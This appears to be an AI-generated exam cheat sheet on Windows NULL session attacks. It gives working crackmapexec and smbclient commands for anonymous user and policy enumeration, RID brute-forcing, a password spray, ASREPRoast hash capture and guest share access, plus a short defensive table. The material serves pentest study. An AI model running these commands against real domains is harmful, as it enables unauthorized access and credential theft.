
---

### 📋 Part 2: The Cheat Sheet


---


## 📋 Overview

A NULL Session is an anonymous connection to the Windows Inter-Process Communication (IPC$) service. If misconfigured, it allows attackers to query the Domain Controller remotely without authentication. 

**Key Concepts:**
- NULL Session / Anonymous IPC$ Access
- Password Policy Enumeration & Analysis
- RID (Relative Identifier) Brute-Forcing
- SMB Share Enumeration Fallbacks

---

## 🔍 Phase 1: Discovery & Enumeration

### 1. Enumerate Password Policy
```bash
# Dump domain password policy anonymously
crackmapexec smb <TARGET_IP> -u '' -p '' --pass-pol

# Export to JSON and format for readability
crackmapexec smb <TARGET_IP> -u '' -p '' --pass-pol --export $(pwd)/passpol.txt
sed -i "s/'/\"/g" passpol.txt
cat passpol.txt | jq
```

### 2. Enumerate Domain Users
```bash
# Standard user enumeration (falls back to SAMRPC if NTLM fails)
crackmapexec smb <TARGET_IP> -u '' -p '' --users --export $(pwd)/users.txt

# Parse exported JSON into a clean wordlist for password spraying
sed -i "s/'/\"/g" users.txt
jq -r '.[]' users.txt > userslist.txt
```

### 3. RID Brute-Forcing (Fallback Method)
*Useful when standard user queries are restricted but anonymous RID cycling is allowed.*
```bash
# Brute force RIDs up to default 4000
crackmapexec smb <TARGET_IP> -u '' -p '' --rid-brute

# Brute force up to a custom maximum RID
crackmapexec smb <TARGET_IP> -u '' -p '' --rid-brute 10000
```

### 4. Enumerate Shared Folders
```bash
# Attempt 1: Pure NULL session
crackmapexec smb <TARGET_IP> -u '' -p '' --shares

# Attempt 2: Fallback to 'guest' account if Attempt 1 returns STATUS_ACCESS_DENIED
crackmapexec smb <TARGET_IP> -u guest -p '' --shares
```

> [!TIP] Hidden Intel in User Descriptions
> Always scan the `--users` output for plaintext passwords accidentally left in account descriptions (e.g., `Account for testing HR App. Password: HRApp123!`).

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| NULL Session Allowed | Unauthenticated enumeration of users, groups, and policies | High |
| Account Lockout Threshold: None | Enables unlimited, undetectable Password Spraying attacks | High |
| Passwords in User Descriptions | Immediate plaintext credential compromise | Critical |
| Guest Account Enabled | Potential unauthorized access to sensitive SMB shares | Medium |

### Password Policy Analysis Checklist
When reviewing `--pass-pol` output, calculate the attack surface:
- [ ] **Min Length:** (e.g., 7 chars) Dictates minimum wordlist length.
- [ ] **Complexity Flags:** If `Domain Password Complex: 1`, passwords *must* contain 3 of 4 categories:
  1. Uppercase letters
  2. Lowercase letters
  3. Base 10 digits (0-9)
  4. Non-alphanumeric/special characters *(Note: Currency symbols like € or £ do NOT count)*
- [ ] **Lockout Threshold:** If "None", password spraying is safe. If set (e.g., 5), spraying must be carefully throttled.
- [ ] **CME Limitation:** CME only reads the *Default* Password Policy. It does **not** detect Fine-Grained Password Policies (Password Setting Objects / PSOs).

---

## ⚔️ Phase 3: Exploitation Preparation

The intelligence gathered directly feeds the next attack phases:

### Attack Vector 1: Password Spraying
Use the generated `userslist.txt` and the known password complexity rules to craft a targeted, safe wordlist.
```bash
# Example safe spray (if lockout is 'None')
crackmapexec smb <TARGET_IP> -u userslist.txt -p 'Summer2023!' --continue-on-success
```

### Attack Vector 2: ASREPRoasting Preparation
The enumerated user list is the exact input needed for ASREPRoasting attacks against users with "Do not require Kerberos preauthentication" enabled.
```bash
crackmapexec smb <TARGET_IP> -u userslist.txt --asreproast asrep_hashes.txt
```

### Attack Vector 3: Share Snooping
If `--shares` reveals `READ` or `READ,WRITE` access to custom shares (e.g., `IT`, `linux01`), manually connect to dump configuration files, scripts, or backups.
```bash
smbclient //<TARGET_IP>/IT -U guest%''
```

---

## 🗺️ Exam Mental Model

```text
NULL Session Detected -> Dump Pass-Pol (Check Lockout/Complexity) -> Enum Users (--users or --rid-brute) -> Parse to Wordlist -> Check Shares (Fallback to 'guest') -> Launch Targeted Password Spray / ASREPRoast
```

> [!SUCCESS] NULL Session Rule of Thumb
> If `--users` fails with an NTLM error, immediately pivot to `--rid-brute`. If `--shares` fails with `STATUS_ACCESS_DENIED`, immediately pivot to `-u guest -p ''`.

---

## 🛡️ Defensive Perspective

| Misconfiguration | Detection | Mitigation |
|---|---|---|
| NULL Session Enabled | Network monitoring for anonymous IPC$ connections | Set "Network access: Do not allow anonymous enumeration of SAM accounts and shares" to Enabled via GPO. |
| No Account Lockout | SIEM alerts on high-volume, low-diversity login failures | Enforce a reasonable Account Lockout Threshold (e.g., 5-10 attempts) and duration. |
| Guest Account Active | Audit of local/domain group memberships | Disable the Guest account entirely. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. NULL sessions allow unauthenticated enumeration of password policies, users, and shares.
> 2. CME exports are single-quoted JSON; use `sed -i "s/'/\"/g"` and `jq` to parse them cleanly.
> 3. If standard user enumeration fails, `--rid-brute` is the reliable fallback (default max 4000).
> 4. CME's `--pass-pol` does **not** detect Fine-Grained Password Policies (PSOs).
> 5. Always try `-u guest -p ''` if anonymous share enumeration returns `STATUS_ACCESS_DENIED`.

---

## 🔗 Related Topics

- [[Password Spraying Techniques]]
- [[Kerberos: ASREPRoasting]]
- [[SMB Share Enumeration & Exploitation]]
- [[Impacket: lookupsid.py (RID Cycling)]]

---

## 🧪 Practice

- [ ] Run `crackmapexec smb <IP> -u '' -p '' --pass-pol` and manually calculate the required password complexity.
- [ ] Export users via `--rid-brute`, format with `sed`/`jq`, and save to a clean `.txt` wordlist.
- [ ] Attempt share enumeration with `''` and fallback to `guest` to observe the difference in output.
```

Let me know if you'd like to dive deeper into any specific command (like how RID brute-forcing actually works under the hood) or if you're ready for the next lecture!